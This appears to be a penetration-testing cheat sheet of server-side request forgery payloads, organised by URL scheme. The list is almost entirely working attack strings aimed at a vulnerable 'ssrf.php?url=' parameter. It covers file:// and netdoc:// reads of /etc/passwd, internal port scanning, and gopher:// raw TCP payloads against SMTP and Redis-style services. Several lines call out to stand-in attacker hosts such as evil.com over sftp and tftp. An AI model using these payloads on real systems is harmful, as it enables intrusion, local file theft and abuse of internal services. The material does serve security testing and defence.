# Protocol/scheme payloads

Once you have any request primitive, try non-HTTP schemes — filters frequently only pattern-match
strings and never check the scheme at all.

- **`file://`** — read local files: `file:///etc/passwd`, `file://\/\/etc/passwd`
- **`http://`** — arbitrary web fetch / internal port scanning:
  `ssrf.php?url=http://127.0.0.1:22`, `:80`, `:443`
- **`gopher://`** — craft raw TCP payloads to text-based protocols, e.g. SMTP:
  `gopher://localhost:25/_MAIL%20FROM:<attacker@example.com>%0D%0A` — high value against
  Redis/Memcache/FastCGI-style internal services
- **`dict://`** — probe DICT-protocol services:
  `dict://<user>;<auth>@<host>:<port>/d:<word>:<database>:<n>`, e.g.
  `ssrf.php?url=dict://attacker:11111/`
- **`sftp://`** — `ssrf.php?url=sftp://evil.com:11111/`
- **`tftp://`** (UDP) — `ssrf.php?url=tftp://evil.com:12346/TESTUDPPACKET`
- **`ldap://`** — `ssrf.php?url=ldap://localhost:11211/%0astats%0aquit`
- **`netdoc://`** — Java wrapper for payloads needing literal `\n`/`\r`:
  `ssrf.php?url=netdoc:///etc/passwd`
- **`jar:scheme://domain/path!/`** — fully blind (no output): `jar:http://127.0.0.1!/`,
  `jar:https://127.0.0.1!/`, `jar:ftp://127.0.0.1!/`
